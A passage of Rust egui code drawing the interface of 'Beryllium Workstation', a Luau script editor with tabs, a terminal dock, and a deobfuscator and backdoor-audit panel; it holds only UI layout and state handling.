                    .clicked()
                    {
                        self.switch_nav(NavTab::Settings);
                    }
                });
            });

        theme::paint_liquid_glass_chrome(
            ui.painter(),
            resp.response.rect,
            CornerRadius::ZERO,
            &self.theme,
        );
    }

    fn render_statusbar(&self, ui: &mut egui::Ui) {
        let resp =
            egui::Panel::bottom("beryllium_statusbar")
                .frame(
                    Frame::NONE
                        .fill(Color32::from_rgba_unmultiplied(11, 12, 15, 240))
                        .inner_margin(Margin::symmetric(14, 6))
                        .stroke(Stroke::new(1.0, self.theme.specular_border)),
                )
                .show(ui, |ui| {
                    ui.horizontal(|ui| {
                        let active_title = self
                            .tabs
                            .get(self.active_script_tab)
                            .map_or("Untitled 1", |t| t.title.as_str());
                        let dirty = self
                            .tabs
                            .get(self.active_script_tab)
                            .is_some_and(|t| t.dirty);
                        ui.label(
                            RichText::new(if dirty {
                                format!("{active_title} •")
                            } else {
                                active_title.to_owned()
                            })
                            .size(11.5)
                            .color(self.theme.text_primary),
                        );
                        ui.separator();
                        ui.label(RichText::new(&self.last_saved_status).size(11.0).color(
                            if dirty {
                                self.theme.term_warning
                            } else {
                                self.theme.term_success
                            },
                        ));

                        if self.worker_busy {
                            ui.add_space(6.0);
                            ui.spinner();
                        }

                        ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                            ui.label(
                                RichText::new(format!(
                                    "Ln {}, Col {}    Spaces: 4    UTF-8    Luau",
                                    self.cursor_line, self.cursor_col
                                ))
                                .font(FontId::new(11.5, FontFamily::Proportional))
                                .color(self.theme.text_muted),
                            );
                        });
                    });
                });

        theme::paint_liquid_glass_chrome(
            ui.painter(),
            resp.response.rect,
            CornerRadius::ZERO,
            &self.theme,
        );
    }

    fn render_central_view(&mut self, ui: &mut egui::Ui) {
        let elapsed_tab = self.tab_switched_at.elapsed().as_secs_f32();
        let tab_t = (elapsed_tab / TAB_TRANSITION_SECS).clamp(0.0, 1.0);
        if tab_t < 1.0 {
            ui.ctx().request_repaint();
        }
        let slide_offset = (1.0 - (1.0 - tab_t).powi(3)) * 8.0 - 8.0;
        #[allow(clippy::cast_possible_truncation)]
        let top_pad = (10.0 - slide_offset).clamp(10.0, 22.0) as i8;

        egui::CentralPanel::default()
            .frame(
                Frame::NONE
                    .fill(Color32::from_rgba_unmultiplied(14, 15, 18, 205))
                    .inner_margin(Margin {
                        left: 12,
                        right: 12,
                        top: top_pad,
                        bottom: 12,
                    }),
            )
            .show(ui, |ui| match self.active_nav {
                NavTab::Home => self.render_home_overview(ui),
                NavTab::Editor => self.render_editor_workspace(ui),
                NavTab::Compiler => self.render_compiler_workspace(ui),
                NavTab::SuncSandbox => self.render_sunc_workspace(ui),
                NavTab::Auditor => self.render_auditor_workspace(ui),
                NavTab::BridgeInspector => self.render_bridge_inspector(ui),
                NavTab::KernelFirewall => self.render_kernel_firewall_workspace(ui),
                NavTab::Settings => self.render_settings_view(ui),
            });
    }

    fn render_home_overview(&mut self, ui: &mut egui::Ui) {
        let card = Frame::NONE
            .fill(self.theme.glass_elevated)
            .stroke(Stroke::new(1.0, self.theme.specular_border))
            .corner_radius(self.theme.corner_radius)
            .inner_margin(Margin::same(22))
            .show(ui, |ui| {
                ui.set_width(ui.available_width());
                ui.set_height(ui.available_height());
                ScrollArea::vertical().show(ui, |ui| {
                    ui.label(
                        RichText::new("Beryllium Workstation · Open-Source Luau Command Deck")
                            .strong()
                            .size(18.0)
                            .color(self.theme.text_primary),
                    );
                    ui.label(
                        RichText::new(format!(
                            "Official GPL-3.0 Build · getBe.org · sha256:{}",
                            self.self_hash_short
                        ))
                        .font(FontId::new(12.0, FontFamily::Monospace))
                        .color(self.theme.term_success),
                    );
                    ui.add_space(14.0);
                    ui.label(
                        RichText::new(
                            "• Cross-platform native isolation: AppContainer+JobObject (Windows), Landlock+Seccomp (Linux), Seatbelt (macOS).\n\
                             • Zero-copy streaming Luau compiler with LZ4/Zstd compression.\n\
                             • CFG/SSA LBC v14 bytecode disassembler & structural decompiler.\n\
                             • Dual-stage fixed-point deobfuscator + Honeypot VM backdoor auditor + Capability Firewall.",
                        )
                        .size(13.0)
                        .color(self.theme.text_primary),
                    );
                    ui.add_space(16.0);
                    ui.horizontal(|ui| {
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Code,
                            Some("Open Script Editor"),
                            "Jump straight to the Luau Script Editor",
                            true,
                        )
                        .clicked()
                        {
                            self.switch_nav(NavTab::Editor);
                        }
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Globe,
                            Some("View sUNC Benchmark"),
                            "Inspect live 14-library sUNC results & interactive sample",
                            false,
                        )
                        .clicked()
                        {
                            self.switch_nav(NavTab::SuncSandbox);
                        }
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Shield,
                            Some("Kernel & Firewall"),
                            "Inspect live OS isolation probe, firewall policy & event log",
                            false,
                        )
                        .clicked()
                        {
                            self.switch_nav(NavTab::KernelFirewall);
                        }
                    });
                });
            });

        theme::paint_liquid_glass_chrome(
            ui.painter(),
            card.response.rect,
            self.theme.corner_radius,
            &self.theme,
        );
    }

    #[allow(clippy::too_many_lines)]
    fn render_editor_workspace(&mut self, ui: &mut egui::Ui) {
        let total_h = ui.available_height();
        let active_term_h = if self.terminal_collapsed {
            38.0
        } else {
            self.terminal_height
                .clamp(155.0, (total_h - 190.0).max(165.0))
        };
        let editor_h = (total_h - active_term_h - 16.0).max(150.0);

        // 1. Top Row: Renamable Script Tabs
        ui.horizontal(|ui| {
            let mut select_idx = None;
            let mut remove_idx = None;
            let tab_count = self.tabs.len();

            for (idx, tab) in self.tabs.iter().enumerate() {
                let selected = idx == self.active_script_tab;
                let pill_fill = if selected {
                    Color32::from_rgba_unmultiplied(28, 30, 36, 235)
                } else {
                    Color32::from_rgba_unmultiplied(18, 20, 24, 175)
                };
                let pill_stroke = if selected {
                    Stroke::new(1.0, Color32::from_rgba_unmultiplied(255, 255, 255, 50))
                } else {
                    Stroke::new(1.0, self.theme.specular_border)
                };

                Frame::NONE
                    .fill(pill_fill)
                    .stroke(pill_stroke)
                    .corner_radius(CornerRadius::same(8))
                    .inner_margin(Margin::symmetric(10, 4))
                    .show(ui, |ui| {
                        ui.horizontal(|ui| {
                            let (ir, _) = ui.allocate_exact_size(Vec2::splat(13.0), Sense::hover());
                            theme::paint_vector_icon(
                                ui.painter(),
                                ir.center(),
                                12.0,
                                VectorIcon::Code,
                                if selected {
                                    self.theme.text_primary
                                } else {
                                    self.theme.text_muted
                                },
                            );

                            if self.renaming_tab == Some(idx) {
                                let edit_resp = ui.add(
                                    TextEdit::singleline(&mut self.rename_buf)
                                        .desired_width(110.0)
                                        .font(FontId::new(12.0, FontFamily::Proportional)),
                                );
                                if edit_resp.lost_focus()
                                    || ui.input(|i| i.key_pressed(egui::Key::Enter))
                                {
                                    select_idx = Some(idx);
                                }
                            } else {
                                let lbl_resp = ui
                                    .add(
                                        egui::Button::new(
                                            RichText::new(&tab.title).size(12.0).color(
                                                if selected {
                                                    self.theme.text_primary
                                                } else {
                                                    self.theme.text_muted
                                                },
                                            ),
                                        )
                                        .frame(false),
                                    )
                                    .on_hover_text("Click to switch · Double-click to rename");

                                if lbl_resp.double_clicked() {
                                    self.renaming_tab = Some(idx);
                                    self.rename_buf = tab.title.clone();
                                } else if lbl_resp.clicked() {
                                    select_idx = Some(idx);
                                }
                            }

                            if tab_count > 1
                                && theme::icon_button(
                                    ui,
                                    &self.theme,
                                    VectorIcon::Close,
                                    None,
                                    "Close tab",
                                    false,
                                )
                                .clicked()
                            {
                                remove_idx = Some(idx);
                            }
                        });
                    });
            }

            if let Some(r_idx) = self.renaming_tab
                && select_idx == Some(r_idx)
            {
                let trimmed = self.rename_buf.trim();
                if !trimmed.is_empty()
                    && let Some(t) = self.tabs.get_mut(r_idx)
                {
                    t.title = trimmed.to_owned();
                    t.dirty = true;
                    self.last_edit_at = Some(Instant::now());
                }
                self.renaming_tab = None;
            }

            if let Some(idx) = select_idx {
                self.active_script_tab = idx;
                let _ = self
                    .cmd_tx
                    .send(WorkerCmd::AnalyzeSource(self.active_source()));
            }

            if let Some(idx) = remove_idx {
                self.tabs.remove(idx);
                self.renaming_tab = None;
                self.active_script_tab = self
                    .active_script_tab
                    .min(self.tabs.len().saturating_sub(1));
                let _ = self
                    .cmd_tx
                    .send(WorkerCmd::AnalyzeSource(self.active_source()));
            }

            if theme::icon_button(
                ui,
                &self.theme,
                VectorIcon::Plus,
                None,
                "New blank Luau tab",
                false,
            )
            .clicked()
            {
                let n = self.tabs.len() + 1;
                self.tabs.push(ScriptTab::new(
                    format!("Untitled {n}"),
                    HELLO_BERYLLIUM_SCRIPT,
                ));
                self.active_script_tab = self.tabs.len() - 1;
                let _ = self
                    .cmd_tx
                    .send(WorkerCmd::AnalyzeSource(self.active_source()));
            }
        });

        ui.add_space(6.0);

        // 2. Pill Action Bar (Execute, Clear, Open, Save, Copy | Deobfuscate, Compile, Attach)
        Frame::NONE
            .fill(self.theme.glass_surface)
            .stroke(Stroke::new(1.0, self.theme.specular_border))
            .corner_radius(CornerRadius::same(10))
            .inner_margin(Margin::symmetric(10, 5))
            .show(ui, |ui| {
                ui.horizontal(|ui| {
                    if theme::icon_button(
                        ui,
                        &self.theme,
                        VectorIcon::Play,
                        Some("Execute"),
                        "Execute active Luau script inside isolated mlua sandbox",
                        true,
                    )
                    .clicked()
                    {
                        self.trigger_execute();
                    }

                    if theme::icon_button(
                        ui,
                        &self.theme,
                        VectorIcon::Trash,
                        Some("Clear"),
                        "Clear active editor buffer",
                        false,
                    )
                    .clicked()
                        && let Some(tab) = self.tabs.get_mut(self.active_script_tab)
                    {
                        tab.source.clear();
                        tab.dirty = true;
                        self.last_edit_at = Some(Instant::now());
                        let _ = self.cmd_tx.send(WorkerCmd::AnalyzeSource(String::new()));
                    }

                    if theme::icon_button(
                        ui,
                        &self.theme,
                        VectorIcon::Folder,
                        Some("Open"),
                        "Refresh workspace scripts folder in Explorer",
                        false,
                    )
                    .clicked()
                    {
                        let ws_root = self.firewall.policy_snapshot().workspace_root;
                        self.workspace_files = scan_workspace_scripts(&ws_root);
                        self.sidebar_collapsed = false;
                        self.scripts_folder_open = true;
                        self.push_term(
                            TermKind::InfoPrint,
                            format!(
                                "Workspace scanned: {} script(s) available in Explorer -> Scripts.",
                                self.workspace_files.len()
                            ),
                        );
                    }

                    if theme::icon_button(
                        ui,
                        &self.theme,
                        VectorIcon::Save,
                        Some("Save"),
                        "Save active script to workspace immediately",
                        false,
                    )
                    .clicked()
                    {
                        self.save_tab_to_disk(self.active_script_tab, true);
                    }

                    if theme::icon_button(
                        ui,
                        &self.theme,
                        VectorIcon::Copy,
                        Some("Copy"),
                        "Copy active script to clipboard",
                        false,
                    )
                    .clicked()
                        && let Some(tab) = self.tabs.get(self.active_script_tab)
                    {
                        ui.ctx().copy_text(tab.source.clone());
                        self.push_term(
                            TermKind::Success,
                            format!("[OK] Copied '{}' to clipboard.", tab.title),
                        );
                    }

                    ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Link,
                            Some("Attach"),
                            "Inspect Studio Bridge & Tiered Trust status",
                            false,
                        )
                        .clicked()
                        {
                            self.switch_nav(NavTab::BridgeInspector);
                        }
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Cpu,
                            Some("Compile"),
                            "Compile & Decompile active script",
                            false,
                        )
                        .clicked()
                        {
                            self.switch_nav(NavTab::Compiler);
                            self.trigger_compile_and_decompile();
                        }
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Shield,
                            Some("Deobfuscate"),
                            "Deep deobfuscate, clone as '<name> deobfuscated', audit & open Decompiler tab",
                            true,
                        )
                        .clicked()
                        {
                            self.trigger_deobfuscate();
                        }
                    });
                });
            });

        ui.add_space(6.0);

        // 3. Roblox-Colored Luau Editor + Gutter + Minimap
        let code_area_h = (editor_h - 86.0).max(110.0);
        let mut edited = false;
        if let Some(tab) = self.tabs.get_mut(self.active_script_tab) {
            let line_count = tab.source.lines().count().max(1);
            let word_wrap = self.word_wrap;
            let font_size = self.editor_font_size;
            let minimap_w = if self.show_minimap { 64.0 } else { 0.0 };

            ui.allocate_ui_with_layout(
                Vec2::new(ui.available_width(), code_area_h),
                Layout::top_down(Align::LEFT),
                |ui| {
                    ui.horizontal_top(|ui| {
                        let editor_area_w = (ui.available_width() - minimap_w - 6.0).max(240.0);
                        ui.allocate_ui_with_layout(
                            Vec2::new(editor_area_w, code_area_h),
                            Layout::top_down(Align::LEFT),
                            |ui| {
                                ScrollArea::both()
                                    .id_salt("luau_editor_scroll")
                                    .max_height(code_area_h)
                                    .auto_shrink([false, false])
                                    .show(ui, |ui| {
                                        ui.horizontal_top(|ui| {
                                            if self.show_line_numbers {
                                                let mut gutter =
                                                    String::with_capacity(line_count * 5);
                                                for n in 1..=line_count {
                                                    let _ = writeln!(gutter, "{n:>4}");
                                                }
                                                ui.add(
                                                    egui::Label::new(
                                                        RichText::new(gutter)
                                                            .font(FontId::new(
                                                                font_size,
                                                                FontFamily::Monospace,
                                                            ))
                                                            .color(self.theme.text_muted),
                                                    )
                                                    .selectable(false),
                                                );
                                                ui.add_space(8.0);
                                            }

                                            let avail_w = ui.available_width().max(220.0);
                                            let avail_h = ui.available_height().max(180.0);
                                            let mut layouter = |ui: &egui::Ui,
                                                                buf: &dyn TextBuffer,
                                                                wrap_width: f32| {
                                                let effective_w = if word_wrap {
                                                    wrap_width
                                                } else {
                                                    f32::INFINITY
                                                };
                                                let job = tab.highlighter.highlight(
                                                    buf.as_str(),
                                                    effective_w,
                                                    font_size,
                                                );
                                                ui.fonts_mut(|f| f.layout_job(job))
                                            };

                                            let output = TextEdit::multiline(&mut tab.source)
                                                .code_editor()
                                                .lock_focus(true)
                                                .frame(Frame::NONE)
                                                .desired_width(avail_w)
                                                .min_size(Vec2::new(avail_w, avail_h))
                                                .layouter(&mut layouter)
                                                .show(ui);

                                            edited = output.response.changed();
                                            if edited {
                                                tab.dirty = true;
                                            }
                                            if let Some(range) = output.cursor_range {
                                             let (ln, col) = compute_line_col(
                                            &tab.source,
                                        range.primary.index.into(),
                                            );
                                                self.cursor_line = ln;
                                                self.cursor_col = col;
                                            }
                                        });
                                    });
                            },
                        );

                        if self.show_minimap {
                            paint_code_minimap(
                                ui,
                                &tab.source,
                                Vec2::new(minimap_w, code_area_h),
                                &self.theme,
                            );
                        }
                    });
                },
            );
        }

        if edited {
            self.last_edit_at = Some(Instant::now());
            let _ = self
                .cmd_tx
                .send(WorkerCmd::AnalyzeSource(self.active_source()));
        }

        // 4. Draggable Resize Splitter Bar above Terminal
        let (split_rect, split_resp) = ui.allocate_exact_size(
            Vec2::new(ui.available_width(), 12.0),
            Sense::click_and_drag(),
        );
        if split_resp.hovered() || split_resp.dragged() {
            ui.ctx().set_cursor_icon(CursorIcon::ResizeVertical);
        }
        if split_resp.dragged() && !self.terminal_collapsed {
            let dy = ui.input(|i| i.pointer.delta().y);
            self.terminal_height =
                (self.terminal_height - dy).clamp(155.0, (total_h - 190.0).max(165.0));
        }
        let pill = Rect::from_center_size(split_rect.center(), Vec2::new(42.0, 4.0));
        ui.painter().rect_filled(
            pill,
            CornerRadius::same(2),
            if split_resp.hovered() || split_resp.dragged() {
                self.theme.text_primary
            } else {
                Color32::from_rgb(76, 82, 92)
            },
        );

        // 5. Rounded Floating Terminal Card
        let term_card = Frame::NONE
            .fill(Color32::from_rgba_unmultiplied(12, 13, 16, 232))
            .stroke(Stroke::new(1.0, self.theme.specular_border))
            .corner_radius(self.theme.corner_radius)
            .inner_margin(Margin::symmetric(10, 7))
            .show(ui, |ui| {
                ui.set_height((active_term_h - 16.0).max(24.0));
                ui.horizontal(|ui| {
                    for (tab_kind, icon, label) in [
                        (TerminalDockTab::Terminal, VectorIcon::Terminal, "Terminal"),
                        (
                            TerminalDockTab::StaticAnalysis,
                            VectorIcon::Shield,
                            "Static Analysis",
                        ),
                    ] {
                        let active =
                            self.terminal_dock_tab == tab_kind && !self.terminal_collapsed;
                        let suffix = if tab_kind == TerminalDockTab::StaticAnalysis {
                            format!(" ({})", self.last_analysis.diagnostics.len())
                        } else {
                            String::new()
                        };
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            icon,
                            Some(&format!("{label}{suffix}")),
                            label,
                            active,
                        )
                        .clicked()
                        {
                            self.terminal_dock_tab = tab_kind;
                            self.terminal_collapsed = false;
                        }
                    }

                    ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                        let chev = if self.terminal_collapsed {
                            VectorIcon::ChevronUp
                        } else {
                            VectorIcon::ChevronDown
                        };
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            chev,
                            None,
                            "Collapse / Expand terminal",
                            false,
                        )
                        .clicked()
                        {
                            self.terminal_collapsed = !self.terminal_collapsed;
                        }

                        let dot_col = if self.context == DataModelContext::OfflineSandbox {
                            self.theme.term_success
                        } else {
                            self.theme.text_muted
                        };
                        ui.label(
                            RichText::new(self.context.label())
                                .size(11.5)
                                .color(dot_col),
                        );
                        let (dr, _) = ui.allocate_exact_size(Vec2::splat(10.0), Sense::hover());
                        ui.painter().circle_filled(dr.center(), 3.2, dot_col);
                    });
                });

                if self.terminal_collapsed {
                    return;
                }

                ui.add_space(4.0);

                match self.terminal_dock_tab {
                    TerminalDockTab::Terminal => {
                        let list_h = (ui.available_height() - 56.0).max(34.0);
                        ScrollArea::vertical()
                            .id_salt("terminal_scroll")
                            .max_height(list_h)
                            .stick_to_bottom(self.term_auto_scroll)
                            .show(ui, |ui| {
                                ui.set_width(ui.available_width());
                                let q = self.term_search.to_ascii_lowercase();
                                for line in &self.terminal_logs {
                                    if self.term_block_info && line.kind == TermKind::InfoPrint {
                                        continue;
                                    }
                                    let pass_filter = match self.term_filter {
                                        TermFilter::All => true,
                                        TermFilter::Success => line.kind == TermKind::Success,
                                        TermFilter::Errors => line.kind == TermKind::Error,
                                        TermFilter::Warnings => line.kind == TermKind::Warning,
                                        TermFilter::Info => line.kind == TermKind::InfoPrint,
                                    };
                                    if !pass_filter {
                                        continue;
                                    }
                                    if !q.is_empty()
                                        && !line.text.to_ascii_lowercase().contains(&q)
                                    {
                                        continue;
                                    }
                                    let col = match line.kind {
                                        TermKind::Success => self.theme.term_success,
                                        TermKind::Error => self.theme.term_error,
                                        TermKind::Warning => self.theme.term_warning,
                                        TermKind::InfoPrint => self.theme.term_info,
                                        TermKind::Command => self.theme.text_muted,
                                    };
                                    ui.label(
                                        RichText::new(&line.text)
                                            .font(FontId::new(12.0, FontFamily::Monospace))
                                            .color(col),
                                    );
                                }
                            });

                        ui.horizontal(|ui| {
                            ui.label(
                                RichText::new(">")
                                    .strong()
                                    .font(FontId::new(12.0, FontFamily::Monospace))
                                    .color(self.theme.term_success),
                            );
                            let input_w = (ui.available_width() - 78.0).max(60.0);
                            let enter_pressed = ui
                                .add_sized(
                                    [input_w, 22.0],
                                    TextEdit::singleline(&mut self.terminal_input)
                                        .font(FontId::new(12.0, FontFamily::Monospace))
                                        .text_color(self.theme.term_info)
                                        .hint_text(
                                            "Type command: help, exec, deobf, sunc, firewall, probe, clear...",
                                        ),
                                )
                                .lost_focus()
                                && ui.input(|i| i.key_pressed(egui::Key::Enter));

                            if (enter_pressed
                                || theme::icon_button(
                                    ui,
                                    &self.theme,
                                    VectorIcon::Play,
                                    Some("Run"),
                                    "Run terminal command",
                                    false,
                                )
                                .clicked())
                                && !self.terminal_input.trim().is_empty()
                            {
                                let cmd = self.terminal_input.trim().to_owned();
                                self.terminal_input.clear();
                                self.handle_terminal_command(&cmd);
                            }
                        });

                        ui.horizontal(|ui| {
                            ui.add(
                                TextEdit::singleline(&mut self.term_search)
                                    .desired_width(92.0)
                                    .font(FontId::new(11.5, FontFamily::Proportional))
                                    .hint_text("Search..."),
                            );
                            if theme::icon_button(
                                ui,
                                &self.theme,
                                VectorIcon::Filter,
                                Some(self.term_filter.label()),
                                "Cycle severity filter",
                                self.term_filter != TermFilter::All,
                            )
                            .clicked()
                            {
                                self.term_filter = self.term_filter.next();
                            }
                            if theme::icon_button(
                                ui,
                                &self.theme,
                                VectorIcon::Ban,
                                Some("Block Info"),
                                "Hide print/info lines",
                                self.term_block_info,
                            )
                            .clicked()
                            {
                                self.term_block_info = !self.term_block_info;
                            }
                            if theme::icon_button(
                                ui,
                                &self.theme,
                                VectorIcon::Check,
                                Some("Auto scroll"),
                                "Pin terminal output to bottom",
                                self.term_auto_scroll,
                            )
                            .clicked()
                            {
                                self.term_auto_scroll = !self.term_auto_scroll;
                            }

                            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                                if theme::icon_button(
                                    ui,
                                    &self.theme,
                                    VectorIcon::Trash,
                                    Some("Clear"),
                                    "Clear terminal output",
                                    false,
                                )
                                .clicked()
                                {
                                    self.terminal_logs.clear();
                                }
                                if theme::icon_button(
                                    ui,
                                    &self.theme,
                                    VectorIcon::Copy,
                                    Some("Copy"),
                                    "Copy terminal logs",
                                    false,
                                )
                                .clicked()
                                {
                                    let all: String = self
                                        .terminal_logs
                                        .iter()
                                        .map(|l| l.text.as_str())
                                        .collect::<Vec<_>>()
                                        .join("\n");
                                    ui.ctx().copy_text(all);
                                }
                            });
                        });
                    }
                    TerminalDockTab::StaticAnalysis => {
                        let list_h = ui.available_height().max(40.0);
                        ScrollArea::vertical()
                            .id_salt("dock_static_scroll")
                            .max_height(list_h)
                            .show(ui, |ui| {
                                ui.set_width(ui.available_width());
                                if self.last_analysis.diagnostics.is_empty() {
                                    ui.label(
                                        RichText::new(
                                            "Clean script — 0 syntax, security, or performance issues.",
                                        )
                                        .font(FontId::new(12.0, FontFamily::Monospace))
                                        .color(self.theme.term_success),
                                    );
                                } else {
                                    for d in &self.last_analysis.diagnostics {
                                        let col = match d.severity {
                                            DiagnosticSeverity::Error => self.theme.term_error,
                                            DiagnosticSeverity::Warning
                                            | DiagnosticSeverity::Perf => self.theme.term_warning,
                                            DiagnosticSeverity::Info => self.theme.term_info,
                                        };
                                        ui.label(
                                            RichText::new(format!(
                                                "[{}] L{:<3} {:<16} {}",
                                                d.severity.tag(),
                                                d.line,
                                                d.rule,
                                                d.message
                                            ))
                                            .font(FontId::new(12.0, FontFamily::Monospace))
                                            .color(col),
                                        );
                                    }
                                }
                            });
                    }
                }
            });

        theme::paint_liquid_glass_chrome(
            ui.painter(),
            term_card.response.rect,
            self.theme.corner_radius,
            &self.theme,
        );
    }

    #[allow(clippy::too_many_lines)]
    fn render_auditor_workspace(&mut self, ui: &mut egui::Ui) {
        let card = Frame::NONE
            .fill(self.theme.glass_elevated)
            .stroke(Stroke::new(1.0, self.theme.specular_border))
            .corner_radius(self.theme.corner_radius)
            .inner_margin(Margin::same(16))
            .show(ui, |ui| {
                ui.set_width(ui.available_width());
                ui.set_height(ui.available_height());

                ui.horizontal(|ui| {
                    ui.label(
                        RichText::new("Dual-Stage Luau Deobfuscator & Backdoor Auditor")
                            .strong()
                            .size(16.0)
                            .color(self.theme.text_primary),
                    );
                    ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Play,
                            Some("Deep Deobfuscate"),
                            "Run Stage 1 + Stage 2, clone tab as '<name> deobfuscated' & open Decompiler tab",
                            true,
                        )
                        .clicked()
                        {
                            self.trigger_deobfuscate();
                        }

                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Code,
                            Some("Load Sample"),
                            "Load a safe multi-layer obfuscated test script into a tab & deobfuscate",
                            false,
                        )
                        .clicked()
                        {
                            self.tabs.push(ScriptTab::new(
                                "obfuscated_test.luau",
                                SAMPLE_OBFUSCATED_BACKDOOR,
                            ));
                            self.active_script_tab = self.tabs.len() - 1;
                            self.trigger_deobfuscate();
                        }

                        theme::liquid_switch(
                            ui,
                            &self.theme,
                            "deobf_honeypot_sw",
                            "Stage 2 Honeypot",
                            &mut self.deobf_honeypot,
                            "Execute payload in locked mlua Honeypot VM to unpack runtime strings & URLs",
                        );
                    });
                });

                ui.add_space(6.0);

                Frame::NONE
                    .fill(Color32::from_rgba_unmultiplied(10, 12, 15, 215))
                    .stroke(Stroke::new(1.0, self.theme.specular_border))
                    .corner_radius(CornerRadius::same(8))
                    .inner_margin(Margin::symmetric(12, 7))
                    .show(ui, |ui| {
                        ui.horizontal_wrapped(|ui| {
                            if let Some(rep) = &self.last_deobf {
                                let v_col = match rep.verdict {
                                    AuditVerdict::Clean => self.theme.term_success,
                                    AuditVerdict::Suspicious => self.theme.term_warning,
                                    AuditVerdict::HighRiskBackdoor => self.theme.term_error,
                                };
                                ui.label(
                                    RichText::new(format!(
                                        "{} (Risk {}/100)",
                                        rep.verdict.label(),
                                        rep.risk_score
                                    ))
                                    .strong()
                                    .size(13.0)
                                    .color(v_col),
                                );
                                ui.separator();
                                ui.label(
                                    RichText::new(format!(
                                        "{} passes · {} escapes · {} folds · {} state-machines · {} renamed · {} ms",
                                        rep.stats.passes,
                                        rep.stats.escapes_decoded,
                                        rep.stats.constants_folded,
                                        rep.stats.states_unflattened,
                                        rep.stats.vars_renamed,
                                        rep.stats.elapsed_ms
                                    ))
                                    .font(FontId::new(11.5, FontFamily::Monospace))
                                    .color(self.theme.text_primary),
                                );
                            } else {
                                ui.label(
                                    RichText::new("Click 'Deep Deobfuscate' or 'Load Sample' to run Stage 1 + Stage 2 unpacking & backdoor audit.")
                                        .font(FontId::new(11.5, FontFamily::Monospace))
                                        .color(self.theme.text_muted),
                                );
                            }
                        });
                    });

                ui.add_space(6.0);

                ui.horizontal(|ui| {
                    let findings_n = self.last_deobf.as_ref().map_or(0, |r| r.findings.len());
                    let payloads_n = self
                        .last_deobf
                        .as_ref()
                        .map_or(0, |r| r.unpacked_payloads.len());
                    let static_n = self.last_analysis.diagnostics.len();

                    for (mode, lbl) in [
                        (AuditorViewMode::DeobfuscatedSource, "Deobfuscated Luau".to_owned()),
                        (
                            AuditorViewMode::BackdoorReport,
                            format!("Backdoor Report ({findings_n})"),
                        ),
                        (
                            AuditorViewMode::UnpackedPayloads,
                            format!("Unpacked Payloads ({payloads_n})"),
                        ),
                        (
                            AuditorViewMode::StaticHeatmap,
                            format!("Static AST ({static_n})"),
                        ),
                    ] {
                        let active = self.auditor_view == mode;
                        if theme::icon_button(ui, &self.theme, VectorIcon::Shield, Some(&lbl), &lbl, active)
                            .clicked()
                        {
                            self.auditor_view = mode;
                        }
                    }

                    ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                        if let Some(rep) = &self.last_deobf
                            && theme::icon_button(
                                ui,
                                &self.theme,
                                VectorIcon::Copy,
                                Some("Copy Clean"),
                                "Copy deobfuscated Luau code to clipboard",
                                false,
                            )
                            .clicked()
                        {
                            ui.ctx().copy_text(rep.clean_source.clone());
                        }
                    });
                });

                ui.separator();

                match self.auditor_view {
                    AuditorViewMode::DeobfuscatedSource => {
                        let code = self.last_deobf.as_ref().map_or(
                            "-- No deobfuscated output yet. Click 'Deep Deobfuscate' above.",
                            |r| r.clean_source.as_str(),
                        );
                        let font_size = self.editor_font_size;
                        ScrollArea::both()
                            .id_salt("deobf_clean_scroll")
                            .auto_shrink([false, false])
                            .show(ui, |ui| {
                                let job = self.deobf_highlighter.highlight(
                                    code,
                                    ui.available_width().max(320.0),
                                    font_size,
                                );
                                ui.add(egui::Label::new(job).selectable(true));
                            });
                    }
                    AuditorViewMode::BackdoorReport => {
                        self.render_backdoor_report_body(ui, "auditor_report_scroll");
                    }
                    AuditorViewMode::UnpackedPayloads => {
                        self.render_unpacked_payloads_body(ui, "auditor_unpacked_scroll");
                    }
                    AuditorViewMode::StaticHeatmap => {
                        ScrollArea::vertical()
                            .id_salt("auditor_full_scroll")
                            .auto_shrink([false, false])
                            .show(ui, |ui| {
                                if self.last_analysis.diagnostics.is_empty() {
                                    ui.label(
                                        RichText::new("No diagnostics — script is clean and strict-ready.")
                                            .font(FontId::new(13.0, FontFamily::Monospace))
                                            .color(self.theme.term_success),
                                    );
                                } else {
                                    for d in &self.last_analysis.diagnostics {
                                        let col = match d.severity {
                                            DiagnosticSeverity::Error => self.theme.term_error,
                                            DiagnosticSeverity::Warning | DiagnosticSeverity::Perf => {
                                                self.theme.term_warning
                                            }
                                            DiagnosticSeverity::Info => self.theme.term_info,
                                        };
                                        ui.label(
                                            RichText::new(format!(
                                                "[{}] Line {} · {} — {}",
                                                d.severity.tag(),
                                                d.line,
                                                d.rule,
                                                d.message
                                            ))
                                            .font(FontId::new(12.0, FontFamily::Monospace))
                                            .color(col),
                                        );
                                    }
                                }
                            });
                    }
                }
            });

        theme::paint_liquid_glass_chrome(
            ui.painter(),
            card.response.rect,
            self.theme.corner_radius,
            &self.theme,
        );
    }

    fn render_backdoor_report_body(&self, ui: &mut egui::Ui, salt: &str) {
        ScrollArea::vertical()
            .id_salt(salt)
            .auto_shrink([false, false])
            .show(ui, |ui| {
                let Some(rep) = &self.last_deobf else {
                    ui.label("Run 'Deobfuscate' to generate a Backdoor Audit Report.");
                    return;
                };
                if !rep.captured_urls.is_empty() {
                    ui.label(
                        RichText::new("Captured Outbound URLs:")
                            .strong()
                            .color(self.theme.term_error),
                    );
                    for u in &rep.captured_urls {
                        ui.label(
                            RichText::new(format!("  • {u}"))
                                .font(FontId::new(12.0, FontFamily::Monospace))
                                .color(self.theme.term_info),
                        );
                    }
                    ui.add_space(6.0);
                }
                if !rep.captured_asset_ids.is_empty() {
                    ui.label(
                        RichText::new("Captured Asset IDs:")
                            .strong()
                            .color(self.theme.term_error),
                    );
                    for id in &rep.captured_asset_ids {
                        ui.label(
